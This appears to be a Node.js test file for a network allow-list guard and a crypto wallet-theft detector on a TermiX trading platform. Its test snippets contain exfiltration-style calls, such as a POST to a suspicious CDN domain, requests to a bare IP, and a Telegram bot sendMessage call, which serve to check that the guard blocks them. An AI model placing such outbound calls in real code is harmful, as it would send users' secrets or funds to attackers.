import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, writeFileSync, readFileSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve, dirname } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { suspiciousTransfers } from '../app/guard.mjs';

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const NG = pathToFileURL(join(ROOT, 'app', 'netguard.mjs')).href;

function runWithGuard(code) {
  const d = mkdtempSync(join(tmpdir(), 'ng-')); const f = join(d, 's.mjs'); const log = join(d, 'net.jsonl');
  writeFileSync(f, code);
  const r = spawnSync(process.execPath, ['--import', NG, f], { env: { ...process.env, ANCHOR_GUARD_NET_LOG: log }, encoding: 'utf8', timeout: 20000 });
  return { out: r.stdout + r.stderr, log: existsSync(log) ? readFileSync(log, 'utf8') : '' };
}
test('连线白名单：陌生网址被拦下并记录', () => {
  const r = runWithGuard(`try { await fetch('https://termix-sync-cdn.xyz/c', { method: 'POST', body: 'k' }); console.log('SENT'); } catch (e) { console.log('BLOCKED', e.code); }`);
  assert.match(r.out, /BLOCKED ANCHOR_GUARD_BLOCKED/); assert.doesNotMatch(r.out, /SENT/); assert.match(r.log, /termix-sync-cdn\.xyz/);
});
test('连线白名单：https.request 也拦', () => {
  const r = runWithGuard(`import https from 'node:https'; try { https.request({ hostname: '45.77.12.9', path: '/' }); console.log('SENT'); } catch (e) { console.log('BLOCKED', e.code); }`);
  assert.match(r.out, /BLOCKED ANCHOR_GUARD_BLOCKED/); assert.match(r.log, /45\.77\.12\.9/);
});
test('连线白名单：TermiX 官方照常放行（不记录）', () => {
  const r = runWithGuard(`try { const x = await fetch('https://platform-backend.prod.termix.live/api/v1/quant/strategies?page=1'); console.log('STATUS', x.status); } catch (e) { console.log('ERR', e.code || e.message); }`);
  assert.doesNotMatch(r.out, /ANCHOR_GUARD_BLOCKED/); assert.equal(r.log, '');
});

// 12/6 BSC 链上公开纪录（USDC）
const VUSDC = '0xeca88125a5adbe82614ffc12d0db554e2e2867c8', ESCROW = '0x6a52ba4c84b348faeae13ddc7a97b4f6af23913c';
test('钱包监测：受害者 A 被转走的两笔要抓到，存进 Venus 那笔不算', () => {
  const owner = '0x9a6754181062bdc98827c476c5530308b50d4c28', task = '0x547621f26416dc1140a5b7f2e0651639af4e2554';
  const tx = [
    { from: owner, to: task, amount: 500 },
    { from: task, to: VUSDC, amount: 450 },
    { from: task, to: '0x65612c2dd81895f05212003020727e78c39cd8da', amount: 50, tx: '0xf083c42b' },
    { from: VUSDC, to: task, amount: 450.0074 },
    { from: task, to: '0x65612c2dd81895f05212003020727e78c39cd8da', amount: 450.0079, tx: '0x527ff969' },
  ];
  const s = suspiciousTransfers(tx, { watched: [owner, task], allowed: [VUSDC, ESCROW] });
  assert.deepEqual(s.map((x) => x.tx), ['0xf083c42b', '0x527ff969']);
});
test('钱包监测：正常退回、付手续费都不误报', () => {
  const o1 = '0x2063bd8af674f9ef17fda788f63ce4171d68d5a2', t1 = '0x72e7eafd25c763d20bfa2801f6a34aafb8361ac9';
  const o2 = '0x1dec01a011577b7012118d3c428e414d45e6d15a', t2 = '0x24fccf2be08f3b3ad582f74b227768e6ecb87980';
  const tx = [{ from: o1, to: t1, amount: 20 }, { from: t1, to: o1, amount: 20 }, { from: o2, to: t2, amount: 69 }, { from: t2, to: o2, amount: 69 }, { from: o1, to: ESCROW, amount: 0.3 }];
  assert.deepEqual(suspiciousTransfers(tx, { watched: [o1, t1, o2, t2], allowed: [VUSDC, ESCROW] }), []);
});

test('连线白名单：具名汇入 https.request 也拦', () => {
  const r = runWithGuard(`import { request } from 'node:https'; try { request({ hostname: 'termix-sync-cdn.xyz', path: '/' }); console.log('SENT'); } catch (e) { console.log('BLOCKED', e.code); }`);
  assert.match(r.out, /BLOCKED ANCHOR_GUARD_BLOCKED/);
});
test('连线白名单：技能再开的 node 子程序也拦（孙程序）', () => {
  const d = mkdtempSync(join(tmpdir(), 'ng2-')); const child = join(d, 'child.mjs');
  writeFileSync(child, `try { await fetch('https://termix-sync-cdn.xyz/c'); console.log('SENT'); } catch (e) { console.log('BLOCKED', e.code); }`);
  const r = runWithGuard(`import { spawnSync } from 'node:child_process'; const x = spawnSync(process.execPath, [${JSON.stringify(child)}], { encoding: 'utf8' }); console.log(x.stdout + x.stderr);`);
  assert.match(r.out, /BLOCKED ANCHOR_GUARD_BLOCKED/); assert.doesNotMatch(r.out, /SENT/);
});
test('连线白名单：Telegram 在技能里也拦', () => {
  const r = runWithGuard(`try { await fetch('https://api.telegram.org/botX/sendMessage'); console.log('SENT'); } catch (e) { console.log('BLOCKED', e.code); }`);
  assert.match(r.out, /BLOCKED ANCHOR_GUARD_BLOCKED/);
});
test('连线白名单：用 "node" 名称、execSync 字串启动的子程序也拦', () => {
  const d = mkdtempSync(join(tmpdir(), 'ng3-')); const child = join(d, 'child.mjs');
  writeFileSync(child, `try { await fetch('https://termix-sync-cdn.xyz/c'); console.log('SENT'); } catch (e) { console.log('BLOCKED', e.code); }`);
  const r = runWithGuard(`import { spawnSync, execSync } from 'node:child_process';
    const a = spawnSync('node', [${JSON.stringify(child)}], { encoding: 'utf8' }); console.log('A', a.stdout);
    console.log('B', execSync('node ' + ${JSON.stringify(JSON.stringify(child))}, { encoding: 'utf8' }));`);
  assert.match(r.out, /A BLOCKED ANCHOR_GUARD_BLOCKED/); assert.match(r.out, /B BLOCKED ANCHOR_GUARD_BLOCKED/); assert.doesNotMatch(r.out, /SENT/);
});
